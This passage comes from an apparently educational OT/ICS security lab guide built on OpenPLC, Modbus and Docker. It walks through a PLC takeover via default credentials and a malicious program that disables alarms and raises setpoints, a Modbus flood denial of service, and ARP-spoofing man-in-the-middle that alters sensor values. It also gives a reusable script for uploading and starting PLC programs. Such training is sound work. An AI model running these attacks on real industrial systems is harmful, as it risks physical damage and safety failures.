python3 scripts/08_openplc_takeover.py
```

Expected output:
```
  [1/4] Authenticating at http://192.168.10.10:8080 ...
        ✓ Login succeeded (default credentials worked)
  [2/4] Uploading malicious.st...
        Upload HTTP 200
        Server stored as: 235952.st
        Registered in DB: HTTP 200
  [3/4] Compiling 235952.st...
        Compile HTTP 200  (waiting 15s for build...)
  [4/4] Starting PLC...
        Start HTTP 302 (redirect to dashboard)

  ATTACK COMPLETE
  ✗ alarm_high DISABLED — always 0
  ✗ sp_high raised: 800 → 990
```

### Task 5.2 — Verify the Attack

Monitor while the tank fills toward 99%:

```bash
python3 scripts/01_modbus_recon.py --live
```

Watch for:
- `setpoint_high = 990` (was 800)
- `alarm_high = 0` even as level rises above 80%, 85%, 90%
- `pump_1_cmd = 1` — pump keeps running past 80% because sp_high is now 990

### Task 5.3 — Restore Legitimate Program

```bash
python3 scripts/08_openplc_takeover.py --restore
```

Verify alarms work again:
```bash
python3 scripts/01_modbus_recon.py --live
# Wait until level rises past 90% — alarm_high should become 1
```

### Task 5.4 — Manual Deployment via Web IDE

You can also do this manually in the browser:
1. http://localhost:8080 → Programs → **Upload Program**
2. Upload any `.st` file you create
3. Click **Compile** → wait for "Compilation finished successfully!"
4. Click **Start PLC**

This is the equivalent of a legitimate PLC engineer loading new firmware — the only difference is authentication (which is `openplc`/`openplc`).

### Real-World Parallels

| Attack | Year | Technique | Impact |
|--------|------|-----------|--------|
| **Stuxnet** | 2010 | Modified S7-315 program to overdrive centrifuge speeds | Destroyed ~1,000 centrifuges at Natanz |
| **TRITON/TRISIS** | 2017 | Overwrote Schneider Triconex safety system logic | Safety systems disabled; process could run to destruction |
| **INDUSTROYER** | 2016 | Sent IEC-104 switching commands to power grid | Blackout in Kiev |
| **Oldsmar** | 2021 | Operator observed cursor moving; NaOH raised 111× | Caught by observation, no automated detection |

---

## 14. Lab 6 — Denial of Service

**Difficulty:** ⭐⭐ | **Time:** 20 min | **Scripts:** `06_dos.py`

### Background

A DoS on a web server means slow page loads. A DoS on a PLC means the control loop stops executing on schedule — pumps hold their last state, sensors stop being read, operators lose visibility. In a real plant this can cascade into physical damage.

Modbus TCP has no rate limiting. An attacker can send tens of thousands of valid FC3 read requests per second from a single thread.

### Task 6.1 — Baseline Measurement

```python
python3 -c "
import time
from pymodbus.client import ModbusTcpClient

c = ModbusTcpClient('192.168.10.10', port=502)
c.connect()
times = []
for _ in range(20):
    t0 = time.time()
    c.read_holding_registers(1024, 10, slave=1)
    times.append((time.time() - t0) * 1000)
c.close()
print(f'Baseline response: min={min(times):.1f}ms  avg={sum(times)/len(times):.1f}ms  max={max(times):.1f}ms')
"
```

Typical baseline: `min=0.3ms  avg=0.6ms  max=2.1ms`

### Task 6.2 — Run the DoS Attack

```bash
python3 scripts/06_dos.py --threads 20 --duration 30
```

Expected output:
```
  [*] Baseline check — PLC responding normally ✓
  [*] Starting flood...
    t=  1.1s  sent= 62717  rate= 56005/s  PLC: RESPONDING
    t=  2.1s  sent=126610  rate= 59449/s  PLC: RESPONDING
    ...
    t= 30.0s  sent=1850000  rate= 61800/s

  [*] Results:
    Packets sent: 1,850,000
    Avg rate:     62,000 req/s

  [*] Post-attack check:
    ✓ PLC still responding (recovered)
```

In a second terminal during the attack:
```python
python3 -c "
import time
from pymodbus.client import ModbusTcpClient
for i in range(10):
    c = ModbusTcpClient('192.168.10.10', port=502); c.timeout = 2
    t0 = time.time()
    ok = c.connect()
    r = c.read_holding_registers(1024, 2, slave=1) if ok else None
    ms = (time.time()-t0)*1000
    status = 'OK' if (r and not r.isError()) else 'TIMEOUT/ERROR'
    print(f't={i*3}s  {status}  {ms:.0f}ms')
    c.close()
    time.sleep(3)
"
```

### Task 6.3 — Escalate

```bash
python3 scripts/06_dos.py --threads 50 --duration 20
```

### Task 6.4 — Mitigation Demo

What a firewall rule on port 502 would look like:
```bash
# (Run these inside the attacker container with root — for demo only)

# Limit Modbus TCP to 100 connections per second from any source
iptables -A INPUT -p tcp --dport 502 -m limit --limit 100/s --limit-burst 200 -j ACCEPT
iptables -A INPUT -p tcp --dport 502 -j DROP

# Test rate-limited response
python3 scripts/06_dos.py --threads 5 --duration 10

# Remove the rules
iptables -F INPUT
```

---

## 15. Lab 7 — Man-in-the-Middle ARP Spoofing

**Difficulty:** ⭐⭐⭐ | **Time:** 35 min | **Scripts:** `07_mitm.py`

### Background

ARP maps IP → MAC at Layer 2 with no authentication. An attacker on the same subnet can send gratuitous ARP replies claiming any IP is at their MAC:

```
Normal:   Simulator (10.50) → PLC (10.10) direct
MitM:     Simulator → Attacker (10.100) → PLC
          Attacker tells PLC:        "Simulator's IP is at my MAC"
          Attacker tells Simulator:  "PLC's IP is at my MAC"
          IP forwarding passes traffic through (with optional modification)
```

Modbus is unencrypted — the attacker can read and modify every packet in transit.

### Task 7.1 — Record ARP Table Before Attack

```bash
# See MAC addresses before poisoning
arp -n
ip neigh show
```

Note the real MAC of the PLC (192.168.10.10) and Simulator (192.168.10.50).

### Task 7.2 — Passive Capture Before MitM

```bash
tcpdump -i eth0 -w /tmp/before_mitm.pcap 'port 502' &
sleep 20
kill %1
tcpdump -r /tmp/before_mitm.pcap -n | head -10
```

Count FC16 write packets (from simulator to PLC):
```bash
tcpdump -r /tmp/before_mitm.pcap -n 'port 502' 2>/dev/null | grep "10.50" | wc -l
```

### Task 7.3 — Intercept Mode (Passive MitM)

```bash
python3 scripts/07_mitm.py
```

Expected output:
```
  PLC (192.168.10.10): 02:42:c0:a8:0a:0a
  Sim (192.168.10.50): 02:42:c0:a8:0a:32
  Us:                  02:42:c0:a8:0a:64

  [+] IP forwarding enabled
  [*] ARP poisoning active

    #    Source → Dest                     Operation
    --------------------------------------------------
    [1]  192.168.10.50 → 192.168.10.10    ReadHR  addr=1026  count=2
    [2]  192.168.10.10 → 192.168.10.50    ReadHR  addr=1024  count=0
    [3]  192.168.10.50 → 192.168.10.10    WriteMultiReg  start_addr=1024  count=2
```

Traffic is still flowing to the PLC (check `python3 scripts/01_modbus_recon.py` in another terminal — scan_counter should keep incrementing). The attacker is an invisible relay.

### Task 7.4 — Active MitM: Modify Data in Flight

Stop the previous (Ctrl+C), then:

```bash
python3 scripts/07_mitm.py --modify
```

While running, monitor in another terminal:
```bash
python3 scripts/01_modbus_recon.py --live
```

You'll see HR1024 (tank_level) stuck at 950 (95.0%) even though the simulator is writing the actual level. The PLC stops the pump. The real tank drains. The FUXA display shows 95% — identical to the direct sensor spoof in Lab 2, but the simulator is not the source.

### Task 7.5 — Drop Writes Mode

```bash
python3 scripts/07_mitm.py --drop-writes
```

All FC16 Write packets from the simulator are silently discarded. The PLC's last tank_level value is frozen. The PLC continues running its scan cycle (scan_counter keeps incrementing) but makes decisions based on stale data.

### Task 7.6 — Wireshark Analysis

```bash
# Capture a complete MitM session
tcpdump -i eth0 -w /tmp/mitm_session.pcap &
python3 scripts/07_mitm.py --modify &
MITM_PID=$!
sleep 30
kill %1 $MITM_PID 2>/dev/null

# Copy to host
# (run from host terminal)
docker cp ot-attacker:/tmp/mitm_session.pcap ~/Desktop/mitm_session.pcap
open ~/Desktop/mitm_session.pcap
```

In Wireshark:
1. Filter `modbus`
2. Find a FC16 Write from 192.168.10.50 → 192.168.10.10
3. Expand `Modbus` layer → Register 1 should show `950` (modified) instead of the real level
4. Filter `arp` — you'll see the attacker sending periodic ARP replies to both targets

### Task 7.7 — ARP Restoration Verification

After Ctrl+C on the MitM script, it restores the ARP tables:
```bash
arp -n
# Should show original MAC addresses
```

### Why MitM vs. Direct Write?

| | Direct Modbus Write (Lab 2) | MitM + Modify (Lab 7) |
|--|--|--|
| Attacker appears in traffic? | Yes — attacker's IP is the source | No — traffic looks like simulator→PLC |
| Works if firewall whitelists simulator IP? | No — attacker's IP blocked | Yes — attacker's packets look like simulator |
| Complexity | One pymodbus call | ARP, IP forwarding, packet parsing |

---

## 16. Technical Reference

### OpenPLC API (for custom scripts)

```python
import requests, time, re

session = requests.Session()
BASE = "http://192.168.10.10:8080"
CREDS = {"username": "openplc", "password": "openplc"}

# 1. Login
session.post(f"{BASE}/login", data=CREDS)

# 2. Upload .st file → get random server filename
with open("my_program.st", "rb") as f:
    r = session.post(f"{BASE}/upload-program",
                     files={"file": ("my_program.st", f, "text/plain")})
# Parse random filename from response HTML
match = re.search(r"value='(\d+\.st)'[^>]*id='prog_file'", r.text)
server_file = match.group(1) if match else "my_program.st"

# 3. Register in DB
session.post(f"{BASE}/upload-program-action", data={
    "prog_name": "MyProgram",
    "prog_descr": "Description",
    "prog_file": server_file,
    "epoch_time": str(int(time.time())),
})

# 4. Compile (wait for it to finish)
session.get(f"{BASE}/compile-program?file={server_file}")
time.sleep(15)

# 5. Start  (NOTE: underscore, not hyphen — /start-plc is 404)
session.get(f"{BASE}/start_plc")
```

### PLC Program Structure (IEC 61131-3 Structured Text)

```st
PROGRAM PumpStation
  VAR
    tank_level AT %MW0 : INT;    (* address %MWn → Modbus HR(1024+n) *)
    pump_1_cmd AT %MW2 : INT;
    sp_high    AT %MW6 : INT;
    ...
  END_VAR

  (* Initialization guard — use register value 0 as "not yet set" *)
  IF sp_high = 0 THEN
    sp_high := 800;
    sp_low  := 200;
  END_IF;

  (* Main logic *)
  IF tank_level < sp_low THEN
    pump_1_cmd := 1;
  END_IF;

END_PROGRAM

CONFIGURATION Config0
  RESOURCE Res0 ON PLC
    TASK task0(INTERVAL := T#100ms, PRIORITY := 0);   (* 100ms scan cycle *)
    PROGRAM inst0 WITH task0 : PumpStation;
  END_RESOURCE
END_CONFIGURATION
```

**Compiler notes (this OpenPLC build):**
- Use ASCII characters only — em-dashes (`—`) in comments crash the `iec2c` compiler
- Do not mix `AT`-located variables with non-located variables in the same `VAR` block
- Use `IF sp_high = 0 THEN ... END_IF` as initialization guard (no `RETAIN` support)

### Modbus Register Address Formula

```
Modbus Holding Register address = %MW register number + 1024

Examples:
  %MW0 (tank_level)     = read_holding_registers(1024, ...)
  %MW2 (pump_1_cmd)     = read_holding_registers(1026, ...)
  %MW6 (setpoint_high)  = write_register(1030, value, ...)
  %MW8 (emergency_stop) = write_register(1032, value, ...)
```

This offset is defined as `MIN_16B_RANGE = 1024` in `/workdir/webserver/core/modbus.cpp` inside the OpenPLC container.

### Conpot Internal Ports

Conpot does not use standard OT ports internally:

```
S7comm:    internal port 10201  (not 102)
Modbus:    internal port 5020   (not 502)

docker-compose.yml maps:
  10102:10201   (host:container for S7)
  5021:5020     (host:container for Modbus)

python-snap7 connection from attacker:
  client.connect('192.168.10.20', rack=0, slot=1, tcpport=10201)
```

### OPC-UA Node Paths

```python
# Full path to any sensor node
objects    = await client.nodes.root.get_child(["0:Objects"])
rtu        = await objects.get_child(["2:RTU-001"])
temp_node  = await rtu.get_child(["2:Temperature_TT101"])

# Available nodes:
#   2:Temperature_TT101   Float  °C
#   2:Pressure_PT201      Float  bar
#   2:FlowRate_FT301      Float  L/min
#   2:Level_LT401         Float  %
#   2:Vibration_VT501     Float  mm/s
#   2:Status_ST601        Int32  0=OK, 1=WARN, 2=ALARM
```

---

## 17. Troubleshooting

### PLC registers all show 0 / scan_counter frozen

The PLC is running the blank_program (empty). Trigger a recompile:

```bash
# From inside PLC container
docker exec ot-plc bash -c "
COOKIE=\$(mktemp)
curl -sc \$COOKIE -b \$COOKIE --data 'username=openplc&password=openplc' http://localhost:8080/login > /dev/null
curl -sc \$COOKIE -b \$COOKIE 'http://localhost:8080/stop_plc' > /dev/null
sleep 2
curl -sc \$COOKIE -b \$COOKIE --data 'prog_name=PumpStation&prog_descr=OT+Lab&prog_file=pump_station.st&epoch_time=\$(date +%s)' http://localhost:8080/upload-program-action > /dev/null
curl -sc \$COOKIE -b \$COOKIE 'http://localhost:8080/compile-program?file=pump_station.st' > /dev/null
sleep 20
curl -sc \$COOKIE -b \$COOKIE 'http://localhost:8080/start_plc' > /dev/null
echo Done
"
```

Or, rebuild the image entirely:
```bash
docker compose up --build -d openplc
```

### Simulator failing to connect to PLC

The simulator starts before OpenPLC is healthy. Wait for the healthcheck to pass:
```bash
docker compose ps    # wait for (healthy)
docker compose restart simulator
docker compose logs simulator | tail -5
# Should show: [SIM] Connected to OpenPLC at 192.168.10.10:502
```

### OpenPLC Web IDE shows 404 on start_plc

The endpoint is `/start_plc` with an **underscore**, not `/start-plc` with a hyphen. If you're writing custom scripts, use:
```python
session.get("http://192.168.10.10:8080/start_plc")   # correct
```

### S7 connection times out / DB1 read fails

Conpot simulates enough S7 to return CPU info and accept connections, but it may not return full DB1 data for all queries. The nmap `s7-info` script and the basic connection always work. For deeper access on a real device, use the actual python-snap7 connection shown in Lab 3.

### Port conflicts on host

If ports 8080, 1881, 4840, 5020, or 10102 are in use by other applications, edit `docker-compose.yml` and change the **left side** of the port mapping:

```yaml
ports:
  - "18080:8080"   # change 8080 → 18080 on host
  - "15020:502"    # change 5020 → 15020 on host
```

Then access the IDE at `http://localhost:18080` and update `PLC_PORT=15020` when running scripts from outside the container.

### Apple Silicon: very slow OpenPLC build

Expected. The OpenPLC image is `linux/amd64` and runs under Rosetta 2. First build takes 10–15 minutes. Nothing to fix — subsequent starts are fast.

### MitM script: "MAC address not found, using broadcast"

This is a scapy warning that happens transiently before ARP poisoning stabilises. The attack still works — ignore it and wait 5–10 seconds for the poison to take effect.

### Full Reset

Removes all containers, networks, and volumes (FUXA config is wiped):
```bash
docker compose down -v
docker compose up --build
```

---

*Educational use only. All attacks target isolated lab containers with no external network access.*
